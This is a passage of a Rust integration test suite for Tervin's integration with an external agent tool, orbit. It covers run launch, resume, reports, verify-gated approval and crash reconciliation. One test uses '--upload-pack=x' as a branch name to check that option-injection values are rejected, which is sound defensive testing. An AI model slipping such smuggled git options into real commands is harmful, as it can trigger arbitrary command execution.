        .iter()
        .find(|t| t.to_status == TaskStatus::InProgress)
        .unwrap();
    assert_eq!(to_progress.actor, MoveActor::Person);
    let to_blocked = moves
        .iter()
        .find(|t| t.to_status == TaskStatus::Blocked)
        .unwrap();
    assert_eq!(
        to_blocked.actor,
        MoveActor::External {
            tool: "orbit".into()
        }
    );
}

#[tokio::test]
async fn the_card_walks_in_progress_blocked_in_progress_in_review() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    let run = f.launch().await;
    assert_eq!(f.status(), TaskStatus::Blocked);
    let view = orbit::runs(&f.host).unwrap();
    assert_eq!(view[0].pill, Pill::WaitingOnYou);
    // Questions answered elsewhere (032's Resolve); the next read finds none open.
    f.answer("questions", "[]", 0);
    orbit::resume(&f.host, &f.task).await.unwrap();
    orbit::settle(&f.host, &run);
    let walked: Vec<TaskStatus> = f
        .host
        .board
        .transitions(&f.task)
        .unwrap()
        .iter()
        .map(|t| t.to_status)
        .collect();
    assert_eq!(
        walked[walked.len() - 4..],
        [
            TaskStatus::InProgress,
            TaskStatus::Blocked,
            TaskStatus::InProgress,
            TaskStatus::InReview
        ]
    );
}

#[tokio::test]
async fn two_sealed_rows_are_written_exit_10_interrupted_then_exit_0_ok_both_ungated_and_external_orbit(
) {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    let run = f.launch().await;
    f.answer("questions", "[]", 0);
    orbit::resume(&f.host, &f.task).await.unwrap();
    orbit::settle(&f.host, &run);
    let mut rows = f.host.store.recent_runs(10).unwrap();
    rows.reverse();
    assert_eq!(rows.len(), 2, "{rows:?}");
    let seen: Vec<(Option<i32>, Outcome)> = rows
        .iter()
        .map(|r| (r.run.exit_code, r.run.outcome))
        .collect();
    assert_eq!(
        seen,
        [(Some(10), Outcome::Interrupted), (Some(0), Outcome::Ok)]
    );
    for row in &rows {
        assert_eq!(row.run.gate, Gate::Ungated);
        assert_eq!(
            row.run.actor,
            Actor::External {
                tool: "orbit".into()
            }
        );
        assert_eq!(row.run.task_id.as_ref(), Some(&f.task));
    }
    assert!(
        rows[0].run.intent.contains("orbit run --goal -"),
        "{}",
        rows[0].run.intent
    );
    assert!(
        rows[0].run.intent.contains("Cache the reader"),
        "{}",
        rows[0].run.intent
    );
    assert!(
        rows[1].run.intent.contains(&format!("orbit resume {run}")),
        "{}",
        rows[1].run.intent
    );
    assert!(matches!(
        f.host.store.verify_ledger().unwrap(),
        block_engine::Verification::Intact { .. }
    ));
}

#[tokio::test]
async fn a_run_tervin_did_not_see_end_is_unobserved_and_the_card_is_reread_from_status() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    // The record of a child whose end Tervin never saw, as a window closed mid-run leaves it.
    orbit::forget_end(&f.host, RUN).unwrap();
    f.answer("status", &fixture("status-succeeded.json"), 0);
    let before = f.host.store.recent_runs(10).unwrap().len();
    orbit::reconcile(&f.host);
    let rows = f.host.store.recent_runs(10).unwrap();
    assert_eq!(rows.len(), before + 1);
    assert_eq!(rows[0].run.outcome, Outcome::Unobserved);
    assert_eq!(rows[0].run.exit_code, None);
    assert_eq!(f.status(), TaskStatus::InReview);
    // Once settled it is not written again.
    orbit::reconcile(&f.host);
    assert_eq!(f.host.store.recent_runs(10).unwrap().len(), before + 1);
}

#[tokio::test]
async fn the_trace_holds_every_replayed_line_with_orbits_category_and_no_ran_observed_or_refused_tag(
) {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    let row = f.host.store.recent_runs(1).unwrap().remove(0);
    let trace = work::read_run_trace_in(&f.host.store, &row.run.id, &f.host.dir).unwrap();
    let reported = trace.reported.as_ref().unwrap();
    assert_eq!(reported.len(), fixture("timeline.ndjson").lines().count());
    let tags: Vec<String> = reported
        .iter()
        .map(|line| match line {
            TimelineLine::Entry(e) => e.category.clone(),
            TimelineLine::Raw(_) => "raw".into(),
        })
        .collect();
    assert_eq!(
        tags,
        [
            "state",
            "state",
            "cost",
            "question",
            "state",
            "telescope",
            "raw"
        ]
    );
    let json = serde_json::to_string(&trace).unwrap();
    for word in ["\"ran\"", "\"observed\"", "\"refused\""] {
        assert!(!json.contains(word), "{word} in {json}");
    }
}

#[tokio::test]
async fn a_question_entry_reads_questions_once() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    let asked: Vec<Call> = f
        .calls()
        .into_iter()
        .filter(|c| c.args[0] == "questions")
        .collect();
    assert_eq!(asked.len(), 1, "{asked:?}");
    assert_eq!(asked[0].args[1], RUN);
    let view = orbit::runs(&f.host).unwrap();
    assert_eq!(view[0].open_questions.len(), 1);
    assert_eq!(view[0].open_questions[0].id, "q-0a1b2c3d4e5f");
}

#[tokio::test]
async fn a_cost_entry_updates_the_cards_cost() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    let view = orbit::runs(&f.host).unwrap();
    assert_eq!(view[0].cost_usd, Some(0.42));
}

#[tokio::test]
async fn a_line_that_is_not_json_is_a_raw_row_and_the_follow_continues() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    // The unreadable line first: what follows it is still read.
    let mut lines = fixture("timeline.ndjson");
    lines.insert_str(0, "orbit: warming up\n");
    f.answer_nth("timeline", 0, &lines, 0);
    f.launch().await;
    let view = orbit::runs(&f.host).unwrap();
    assert_eq!(view[0].cost_usd, Some(0.42));
    assert_eq!(f.status(), TaskStatus::Blocked);
}

#[tokio::test]
async fn a_verb_answering_exit_2_is_drawn_as_usage_with_the_version_and_never_as_orbit_failed() {
    let Some(f) = Fixture::new() else { return };
    f.answer("version", "0.2.2\n", 0);
    f.answer("doctor", "orbit: unknown option --json\n", 2);
    let view = orbit::doctor(&f.host, f.digest().as_deref()).await;
    let said = view.problem.unwrap();
    assert!(said.contains("0.2.2"), "{said}");
    assert!(said.contains("usage"), "{said}");
    assert!(!said.to_lowercase().contains("failed"), "{said}");
}

#[tokio::test]
async fn no_string_on_the_path_contains_approved() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    let sheet = orbit::preview(&f.host, &f.task, "supervised", false)
        .await
        .unwrap();
    let run = f.launch().await;
    f.answer("questions", "[]", 0);
    orbit::resume(&f.host, &f.task).await.unwrap();
    orbit::settle(&f.host, &run);
    let mut said = serde_json::to_string(&sheet).unwrap();
    said.push_str(&serde_json::to_string(&orbit::runs(&f.host).unwrap()).unwrap());
    for row in f.host.store.recent_runs(10).unwrap() {
        said.push_str(&row.run.intent);
    }
    assert!(!said.to_lowercase().contains("approved"), "{said}");
}

// ------------------------------------------------------------------------- resume (T020)

#[tokio::test]
async fn resume_spawns_a_fresh_follow_and_moves_the_card_in_progress() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    let run = f.launch().await;
    f.answer("questions", "[]", 0);
    // Held open so the move can be seen before the run ends.
    f.answer("resume", "", 0);
    orbit::resume(&f.host, &f.task).await.unwrap();
    orbit::settle(&f.host, &run);
    let resumed = f
        .calls()
        .into_iter()
        .find(|c| c.args[0] == "resume")
        .unwrap();
    let root = f.root().display().to_string();
    assert_eq!(
        resumed.args,
        ["resume", RUN, "--repo", &root, "--foreground", "--json"]
    );
    assert!(f
        .calls()
        .iter()
        .all(|c| !c.args.contains(&"--force".to_string())));
    let follows = f.verbs().iter().filter(|v| *v == "timeline").count();
    assert_eq!(follows, 2);
    let walked: Vec<(TaskStatus, MoveActor)> = f
        .host
        .board
        .transitions(&f.task)
        .unwrap()
        .into_iter()
        .map(|t| (t.to_status, t.actor))
        .collect();
    assert!(walked.contains(&(TaskStatus::InProgress, MoveActor::Person)));
    assert_eq!(walked.last().unwrap().0, TaskStatus::InReview);
}

#[tokio::test]
async fn resume_is_offered_only_when_open_questions_is_empty() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    assert!(!orbit::runs(&f.host).unwrap()[0].resume_offered);
    let refused = orbit::resume(&f.host, &f.task).await.unwrap_err();
    assert_eq!(refused.code, "orbit_open_questions");
    assert!(!f.verbs().iter().any(|v| v == "resume"), "{:?}", f.verbs());
    // A re-read that finds them answered, the run still BLOCKED, offers it.
    f.answer("questions", "[]", 0);
    f.answer_nth("status", 1, &fixture("status-blocked.json"), 0);
    let view = orbit::refresh(&f.host, &f.task).await.unwrap();
    assert!(view.resume_offered);
}

// ---------------------------------------------------------------- the report (T026)

#[tokio::test]
async fn a_criterion_matched_on_exact_text_draws_orbits_status_and_artifacts_and_met_at_stays_none()
{
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    f.answer("report", &fixture("report.json"), 0);
    let view = orbit::report(&f.host, &f.task).await.unwrap();
    let matched: Vec<(&str, &str, usize)> = view
        .matched
        .iter()
        .map(|m| (m.criterion_id.as_str(), m.status.as_str(), m.artifacts))
        .collect();
    assert_eq!(matched, [("c1", "supported", 2), ("c2", "supported", 0)]);
    assert!(f
        .host
        .board
        .criteria(&f.task)
        .unwrap()
        .iter()
        .all(|c| c.met_at.is_none()));
    assert!(
        view.sub.contains(&format!("Orbit run {RUN}")),
        "{}",
        view.sub
    );
    assert!(
        view.sub.contains("2 of 2 mandatory criteria supported"),
        "{}",
        view.sub
    );
    assert!(view.sub.contains("by codex"), "{}", view.sub);
    assert!(view.sub.contains("(as reported)"), "{}", view.sub);
}

#[tokio::test]
async fn unmatched_report_criteria_are_counted_as_orbits_own() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    f.answer("report", &fixture("report.json"), 0);
    let view = orbit::report(&f.host, &f.task).await.unwrap();
    assert_eq!(view.own, 1);
}

#[tokio::test]
async fn a_report_branch_becomes_the_task_branch() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    f.answer("report", &fixture("report.json"), 0);
    orbit::report(&f.host, &f.task).await.unwrap();
    let task = f.host.board.task(&f.task).unwrap().unwrap();
    assert_eq!(task.branch.as_deref(), Some("orbit/cache-the-reader"));
    // A branch name that would read as an option is not written.
    f.answer(
        "report",
        &fixture("report.json").replace("orbit/cache-the-reader", "--upload-pack=x"),
        0,
    );
    let _ = orbit::report(&f.host, &f.task).await;
    let task = f.host.board.task(&f.task).unwrap().unwrap();
    assert_eq!(task.branch.as_deref(), Some("orbit/cache-the-reader"));
}

#[tokio::test]
async fn a_null_branch_leaves_the_task_branch_and_reads_base_dot_dot_candidate_in_a_real_repository(
) {
    let Some(f) = Fixture::new() else { return };
    let base = git(f.root(), &["rev-parse", "HEAD"]);
    std::fs::write(f.root().join("source"), "the candidate\n").unwrap();
    git(f.root(), &["commit", "-q", "-am", "candidate"]);
    let candidate = git(f.root(), &["rev-parse", "HEAD"]);
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    let before = f.host.board.task(&f.task).unwrap().unwrap().branch;
    f.answer(
        "report",
        &fixture("report-null-branch.json")
            .replace("BASE", &base)
            .replace("CANDIDATE", &candidate),
        0,
    );
    let view = orbit::report(&f.host, &f.task).await.unwrap();
    assert_eq!(f.host.board.task(&f.task).unwrap().unwrap().branch, before);
    assert_eq!(
        view.range.as_deref(),
        Some(format!("{base}..{candidate}").as_str())
    );
    assert!(view.sub.contains("no evidence record"), "{}", view.sub);
    let files = tervin_app::commands::review_diff(
        &git_service::GitService::new(),
        f.root(),
        git_service::DiffMode::Range {
            base: base.clone(),
            candidate: candidate.clone(),
        },
        None,
    )
    .unwrap();
    assert_eq!(files.len(), 1);
    assert_eq!(files[0].path, "source");
}

#[tokio::test]
async fn report_exit_3_says_not_found_and_the_verdict_stays_usable() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    f.answer(
        "report",
        "{\"error\":{\"code\":\"NOT_FOUND\",\"message\":\"no report\"}}\n",
        3,
    );
    let view = orbit::report(&f.host, &f.task).await.unwrap();
    assert!(
        view.problem.as_deref().unwrap().contains("not found"),
        "{:?}",
        view.problem
    );
    assert!(view.matched.is_empty());
}

#[tokio::test]
async fn verify_exit_14_draws_fail_on_its_tree_hash_with_its_reasons() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    f.answer("verify", &fixture("verify-fail.json"), 14);
    let view = orbit::verify(&f.host, &f.task).await.unwrap();
    assert_eq!(view.verdict, orbit::VerifyVerdict::Fail);
    assert_eq!(
        view.sentence,
        "Orbit verify: FAIL on 4b825dc642cb6eb9a060e54bf8d69288fbee4904, as reported by orbit"
    );
    assert_eq!(view.reasons, ["AC-1: check unit failed"]);
    let call = f
        .calls()
        .into_iter()
        .find(|c| c.args[0] == "verify")
        .unwrap();
    assert_eq!(
        call.args,
        [
            "verify",
            RUN,
            "--repo",
            &f.root().display().to_string(),
            "--json"
        ]
    );
}

#[tokio::test]
async fn verify_runs_only_on_a_press() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    let run = f.launch().await;
    f.answer("questions", "[]", 0);
    f.answer("report", &fixture("report.json"), 0);
    orbit::resume(&f.host, &f.task).await.unwrap();
    orbit::settle(&f.host, &run);
    let _ = orbit::report(&f.host, &f.task).await;
    let _ = orbit::runs(&f.host);
    assert!(!f.verbs().iter().any(|v| v == "verify"), "{:?}", f.verbs());
}

// The whole path, start to report: nothing in another terminal (SC-002).
#[tokio::test]
async fn a_goal_entered_in_tervin_runs_to_an_orbit_report_without_another_terminal() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    let run = f.launch().await;
    f.answer("questions", "[]", 0);
    orbit::resume(&f.host, &f.task).await.unwrap();
    orbit::settle(&f.host, &run);
    f.answer("report", &fixture("report.json"), 0);
    let view = orbit::report(&f.host, &f.task).await.unwrap();
    assert_eq!(view.run_id, RUN);
    assert_eq!(f.status(), TaskStatus::InReview);
}

// -------------------------------------------------- Approve against Orbit's verify (T032)

#[tokio::test]
async fn an_orbit_verify_fail_or_incomplete_refuses_approve_until_an_override_names_its_reason() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    // Nothing verified yet: nothing to refuse on.
    assert_eq!(
        orbit::approval(&f.host.dir, &f.host.root, &f.task, None, None).unwrap(),
        None
    );
    for (code, verdict) in [(14, "FAIL"), (15, "INCOMPLETE")] {
        f.answer(
            "verify",
            &fixture("verify-fail.json").replace("\"FAIL\"", &format!("\"{verdict}\"")),
            code,
        );
        orbit::verify(&f.host, &f.task).await.unwrap();
        let refused = orbit::approval(&f.host.dir, &f.host.root, &f.task, None, None).unwrap_err();
        assert_eq!(refused.code, "orbit_verify_refuses");
        assert!(refused.message.contains(verdict), "{}", refused.message);
        assert!(
            refused.message.contains("AC-1: check unit failed"),
            "{}",
            refused.message
        );
        // A blank reason is no reason.
        assert!(orbit::approval(
            &f.host.dir,
            &f.host.root,
            &f.task,
            Some(&over("  ", TREE)),
            None
        )
        .is_err());
        let noted = orbit::approval(
            &f.host.dir,
            &f.host.root,
            &f.task,
            Some(&over("the check is flaky on CI only", TREE)),
            None,
        )
        .unwrap()
        .unwrap();
        assert!(noted.contains(verdict), "{noted}");
        assert!(noted.contains("the check is flaky on CI only"), "{noted}");
    }
    // A later PASS lifts it.
    f.answer(
        "verify",
        &fixture("verify-fail.json").replace("\"FAIL\"", "\"PASS\""),
        0,
    );
    orbit::verify(&f.host, &f.task).await.unwrap();
    assert_eq!(
        orbit::approval(&f.host.dir, &f.host.root, &f.task, None, None).unwrap(),
        None
    );
}

#[tokio::test]
async fn task_verdicts_three_endings_are_unchanged() {
    // Send back and Reject read nothing of Orbit's; Approve is refused on a failed
    // verify until a reason is given, and then ends as it always did.
    for (verdict, ends, note) in [
        (
            Verdict::SendBack,
            TaskStatus::ReadyForAgent,
            Some("Try again"),
        ),
        (Verdict::Reject, TaskStatus::Cancelled, Some("Not this way")),
        (Verdict::Approve, TaskStatus::Done, None),
    ] {
        let Some(f) = Fixture::new() else { return };
        f.a_run_that_blocks_then_succeeds();
        let run = f.launch().await;
        f.answer("questions", "[]", 0);
        orbit::resume(&f.host, &f.task).await.unwrap();
        orbit::settle(&f.host, &run);
        assert_eq!(f.status(), TaskStatus::InReview);
        let cut = f.reported_cut().await;
        let tree = f.tree(&cut.candidate);
        f.verify_fails_on(&tree).await;
        let cut = (verdict == Verdict::Approve).then_some(&cut);
        let threads = parking_lot::RwLock::new(HashMap::new());
        let worktrees = parking_lot::RwLock::new(HashMap::new());
        let serial = tokio::sync::Mutex::new(());
        let containers = tervin_app::containers::Reaper::new(
            f.dir.path().join("records"),
            f.host.board.clone(),
            git_service::GitService::new(),
        );
        let host = || VerdictHost {
            board: f.host.board.clone(),
            git: git_service::GitService::new(),
            root: f.host.root.clone(),
            threads: &threads,
            worktrees: &worktrees,
            serial: &serial,
            containers: &containers,
            orbit: f.host.dir.clone(),
        };
        if verdict == Verdict::Approve {
            let refused = work::decide_verdict(
                host(),
                &f.task,
                None,
                verdict,
                None,
                None,
                None,
                None,
                cut,
                None,
            )
            .await
            .unwrap_err();
            assert_eq!(refused.code, "orbit_verify_refuses");
            assert_eq!(f.status(), TaskStatus::InReview);
        }
        let reason = over("The check is flaky on CI only", &tree);
        let reason = (verdict == Verdict::Approve).then_some(&reason);
        let decided = work::decide_verdict(
            host(),
            &f.task,
            None,
            verdict,
            note,
            None,
            reason,
            None,
            cut,
            None,
        )
        .await;
        assert_eq!(decided.unwrap().status, ends);
        assert!(f
            .host
            .board
            .verdicts(&f.task)
            .unwrap()
            .last()
            .unwrap()
            .note
            .is_some());
    }
}

// ------------------------------------------------- review round 1 (specs/018-orbit)

fn shown(sheet: &orbit::Sheet) -> Shown {
    Shown {
        mode: sheet.mode.clone(),
        digest: sheet.digest.clone(),
        detach: false,
        line: sheet.line.clone(),
        goal: sheet.goal.clone(),
    }
}

#[tokio::test]
async fn a_project_below_the_repository_top_is_refused_before_anything_spawns() {
    // Orbit reads the configuration at the Git top level, so a sheet read from a
    // nested project's own file would show commands Orbit never runs.
    let Some(f) = Fixture::new() else { return };
    let nested = f.root().join("packages/widget");
    std::fs::create_dir_all(nested.join(".orbit")).unwrap();
    std::fs::write(nested.join(".orbit/config.yaml"), CONFIG).unwrap();
    let host = Host {
        orbit: f.host.orbit.clone(),
        board: f.host.board.clone(),
        store: f.host.store.clone(),
        root: nested.canonicalize().unwrap(),
        dir: f.host.dir.clone(),
        permit: f.host.permit.clone(),
        changed: f.host.changed.clone(),
    };
    let refused = orbit::preview(&host, &f.task, "supervised", false)
        .await
        .unwrap_err();
    assert_eq!(refused.code, "orbit_not_top_level");
    assert!(
        !f.verbs().iter().any(|v| v == "run" || v == "service"),
        "{:?}",
        f.verbs()
    );
}

#[tokio::test]
async fn a_goal_changed_after_the_sheet_refuses_the_spawn() {
    let Some(f) = Fixture::new() else { return };
    let sheet = orbit::preview(&f.host, &f.task, "supervised", false)
        .await
        .unwrap();
    let mut task = f.host.board.task(&f.task).unwrap().unwrap();
    task.body = "Also delete the cache directory.".into();
    f.host.board.update_task(&task).unwrap();
    let refused = orbit::launch(&f.host, &f.task, &shown(&sheet))
        .await
        .unwrap_err();
    assert_eq!(refused.code, "orbit_goal_changed");
    assert!(!f.verbs().iter().any(|v| v == "run"), "{:?}", f.verbs());
    assert_eq!(f.status(), TaskStatus::ReadyForAgent);
}

#[tokio::test]
async fn the_sheet_carries_the_whole_config_and_each_checks_tests_command() {
    let Some(f) = Fixture::new() else { return };
    let config = CONFIG.replace(
        "    command: [cargo, test]\n",
        "    command: [cargo, test]\n    tests_command: [cargo, test, --, --nocapture]\n",
    );
    std::fs::write(f.root().join(".orbit/config.yaml"), &config).unwrap();
    let sheet = orbit::preview(&f.host, &f.task, "supervised", false)
        .await
        .unwrap();
    assert_eq!(sheet.config, config);
    let unit = sheet.checks.iter().find(|c| c.name == "unit").unwrap();
    assert_eq!(
        unit.tests_command.as_deref(),
        Some("cargo test -- --nocapture")
    );
}

#[tokio::test]
async fn doctor_with_a_config_runs_only_with_the_digest_of_the_config_shown() {
    // Doctor builds the providers .orbit/config.yaml names and asks each for its
    // capabilities, so it runs commands from the file like a launch does.
    let Some(f) = Fixture::new() else { return };
    let refused = orbit::doctor(&f.host, None).await;
    assert!(
        refused
            .problem
            .as_deref()
            .unwrap()
            .contains(".orbit/config.yaml"),
        "{refused:?}"
    );
    assert!(!f.verbs().iter().any(|v| v == "doctor"), "{:?}", f.verbs());
    let stale = orbit::doctor(&f.host, Some(&"0".repeat(64))).await;
    assert!(stale.problem.is_some());
    assert!(!f.verbs().iter().any(|v| v == "doctor"), "{:?}", f.verbs());
    let sheet = orbit::preview(&f.host, &f.task, "supervised", false)
        .await
        .unwrap();
    let ran = orbit::doctor(&f.host, Some(&sheet.digest)).await;
    assert!(ran.problem.is_none(), "{ran:?}");
    assert!(f.verbs().iter().any(|v| v == "doctor"), "{:?}", f.verbs());
}

#[tokio::test]
async fn a_start_orbit_refuses_is_sealed_and_the_card_goes_back() {
    let Some(f) = Fixture::new() else { return };
    // Orbit refuses admission and prints no started line.
    f.answer("run", "", 1);
    let sheet = orbit::preview(&f.host, &f.task, "supervised", false)
        .await
        .unwrap();
    orbit::launch(&f.host, &f.task, &shown(&sheet))
        .await
        .unwrap_err();
    let rows = f.host.store.recent_runs(10).unwrap();
    assert_eq!(rows.len(), 1, "{rows:?}");
    assert_eq!(
        rows[0].run.actor,
        Actor::External {
            tool: "orbit".into()
        }
    );
    assert_eq!(rows[0].run.outcome, Outcome::Failed);
    assert_eq!(rows[0].run.task_id.as_ref(), Some(&f.task));
    assert_eq!(f.status(), TaskStatus::ReadyForAgent);
}

#[tokio::test]
async fn a_row_sealed_before_the_record_saw_it_is_found_and_not_appended_again() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    let run = f.launch().await;
    // The first child's row is in the ledger; model a crash before the record said so.
    orbit::forget_end_keeping_row(&f.host, &run).unwrap();
    orbit::reconcile(&f.host);
    let rows = f.host.store.recent_runs(10).unwrap();
    assert_eq!(rows.len(), 1, "{rows:?}");
    let view = orbit::runs(&f.host).unwrap();
    assert!(view[0].problem.is_none(), "{:?}", view[0].problem);
}

#[tokio::test]
async fn a_resumed_follow_that_replays_the_backlog_counts_each_entry_once() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    // The real follow starts from the run's first entry every time.
    let first = fixture_named("timeline.ndjson");
    let second = format!("{}{}", first, fixture_named("timeline-resumed.ndjson"));
    f.answer_nth("timeline", 1, &second, 0);
    let run = f.launch().await;
    let once = orbit::runs(&f.host).unwrap()[0].cost_usd;
    f.answer("questions", "[]", 0);
    orbit::resume(&f.host, &f.task).await.unwrap();
    orbit::settle(&f.host, &run);
    let added: f64 = fixture_named("timeline-resumed.ndjson")
        .lines()
        .filter_map(|l| serde_json::from_str::<serde_json::Value>(l).ok())
        .filter(|v| v["category"] == "cost")
        .filter_map(|v| v["data"]["cost_usd"].as_f64())
        .sum();
    let total = orbit::runs(&f.host).unwrap()[0].cost_usd.unwrap();
    assert!(
        (total - (once.unwrap_or_default() + added)).abs() < 1e-9,
        "{total}"
    );
    let captured = std::fs::read_to_string(f.host.dir.join(format!("{run}.ndjson"))).unwrap();
    let keys: Vec<String> = captured
        .lines()
        .filter_map(|l| serde_json::from_str::<serde_json::Value>(l).ok())
        .filter_map(|v| v["key"].as_str().map(String::from))
        .collect();
    let mut unique = keys.clone();
    unique.sort();
    unique.dedup();
    assert_eq!(keys.len(), unique.len(), "{keys:?}");
}

#[tokio::test]
async fn status_is_asked_for_the_one_run() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    let asked: Vec<_> = f
        .calls()
        .into_iter()
        .filter(|c| c.args[0] == "status")
        .collect();
    assert!(!asked.is_empty());
    for call in asked {
        assert_eq!(call.args[1], RUN, "{:?}", call.args);
    }
}

#[tokio::test]
async fn a_verify_without_a_verdict_keeps_the_last_fail_and_another_projects_run_is_not_read() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    f.answer("verify", &fixture("verify-fail.json"), 14);
    orbit::verify(&f.host, &f.task).await.unwrap();
    // Exit 5: Orbit could not reach a verdict this time.
    f.answer("verify", "", 5);
    orbit::verify(&f.host, &f.task).await.unwrap();
    let refused = orbit::approval(&f.host.dir, &f.host.root, &f.task, None, None).unwrap_err();
    assert_eq!(refused.code, "orbit_verify_refuses");
    // The same Task id under another project's root reads nothing of this one.
    assert_eq!(
        orbit::approval(&f.host.dir, Path::new("/elsewhere"), &f.task, None, None).unwrap(),
        None
    );
}

#[tokio::test]
async fn the_report_names_the_review_of_the_reported_tree_and_not_the_first() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    let tree = "4b825dc642cb6eb9a060e54bf8d69288fbee4904";
    let report = fixture("report.json").replace(
        "\"reviews\":[{",
        "\"reviews\":[{\"id\":\"rv-0\",\"provider\":\"claude\",\"model\":null,\"verdict\":\"REPAIR_REQUIRED\",\"tree_hash\":\"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\",\"findings\":2},{",
    );
    assert!(report.contains(tree));
    f.answer("report", &report, 0);
    let view = orbit::report(&f.host, &f.task).await.unwrap();
    assert!(view.sub.contains("review APPROVE by codex"), "{}", view.sub);
    assert!(!view.sub.contains("REPAIR_REQUIRED"), "{}", view.sub);
}

// ------------------------------------------------- after review round 1 (coordinator)

#[tokio::test]
async fn the_attempt_is_on_file_before_orbit_starts_and_a_crash_after_the_spawn_is_found() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    let run_call = f.calls().iter().position(|c| c.args[0] == "run").unwrap();
    let listed =
        std::fs::read_to_string(f.dir.path().join(format!("calls/{run_call}.ls"))).unwrap();
    assert!(listed.lines().any(|l| l.ends_with(".pending")), "{listed}");
    // Model the window closing after the spawn: the attempt the child saw is back on file.
    let pending = f.pending_at("run");
    std::fs::copy(&pending, f.host.dir.join(pending.file_name().unwrap())).unwrap();
    let before = f.host.store.recent_runs(10).unwrap().len();
    orbit::reconcile(&f.host);
    let rows = f.host.store.recent_runs(10).unwrap();
    // The launch's own row is already sealed, so the leftover attempt is found, not doubled.
    assert_eq!(rows.len(), before, "{rows:?}");
    assert!(!std::fs::read_dir(&f.host.dir).unwrap().any(|e| e
        .unwrap()
        .path()
        .extension()
        .is_some_and(|x| x == "pending")));
}

#[tokio::test]
async fn an_attempt_whose_window_closed_before_any_run_is_sealed_unobserved_and_the_card_goes_back()
{
    let Some(f) = Fixture::new() else { return };
    // Orbit is slow to print its first line; the attempt is captured while it waits.
    f.answer("run", "", 1);
    let sheet = orbit::preview(&f.host, &f.task, "supervised", false)
        .await
        .unwrap();
    orbit::launch(&f.host, &f.task, &shown(&sheet))
        .await
        .unwrap_err();
    let pending = f.pending_at("run");
    // A second store: the refused start's row is from the run that did not crash.
    let fresh = Arc::new(block_engine::Store::open_in_memory().unwrap());
    let host = Arc::new(Host {
        orbit: f.host.orbit.clone(),
        board: f.host.board.clone(),
        store: fresh.clone(),
        root: f.host.root.clone(),
        dir: f.host.dir.clone(),
        permit: f.host.permit.clone(),
        changed: f.host.changed.clone(),
    });
    std::fs::copy(&pending, f.host.dir.join(pending.file_name().unwrap())).unwrap();
    f.host
        .board
        .move_task(
            &f.task,
            TaskStatus::InProgress,
            &MoveActor::Person,
            None,
            tervin_core::now(),
        )
        .unwrap();
    orbit::reconcile(&host);
    let rows = fresh.recent_runs(10).unwrap();
    assert_eq!(rows.len(), 1, "{rows:?}");
    assert_eq!(rows[0].run.outcome, Outcome::Unobserved);
    assert_eq!(
        rows[0].run.actor,
        Actor::External {
            tool: "orbit".into()
        }
    );
    assert_eq!(f.status(), TaskStatus::ReadyForAgent);
}

#[tokio::test]
async fn a_resume_whose_child_cannot_start_is_sealed_failed_and_the_card_goes_back() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    f.answer("questions", "[]", 0);
    // The stand-in removes itself as it answers, so the resume child cannot start.
    f.control("questions", "unlink", "");
    let before = f.host.store.recent_runs(10).unwrap().len();
    orbit::resume(&f.host, &f.task).await.unwrap_err();
    let rows = f.host.store.recent_runs(10).unwrap();
    assert_eq!(rows.len(), before + 1, "{rows:?}");
    assert_eq!(rows[0].run.outcome, Outcome::Failed);
    assert!(
        rows[0]
            .run
            .intent
            .starts_with(&format!("orbit resume {RUN}")),
        "{}",
        rows[0].run.intent
    );
    assert_eq!(f.status(), TaskStatus::Blocked);
    // The run is where the failed press found it, so Resume is still offered.
    assert!(orbit::runs(&f.host).unwrap()[0].resume_offered);
    // The attempt has its end, so nothing waits for a reconcile.
    let before = f.host.store.recent_runs(10).unwrap().len();
    orbit::reconcile(&f.host);
    assert_eq!(f.host.store.recent_runs(10).unwrap().len(), before);
}

#[tokio::test]
async fn opening_a_project_reconciles_its_runs_once() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    orbit::forget_end(&f.host, RUN).unwrap();
    f.answer("status", &fixture("status-succeeded.json"), 0);
    let before = f.host.store.recent_runs(10).unwrap().len();
    orbit::opened(&f.host);
    assert_eq!(f.host.store.recent_runs(10).unwrap().len(), before + 1);
    assert_eq!(f.status(), TaskStatus::InReview);
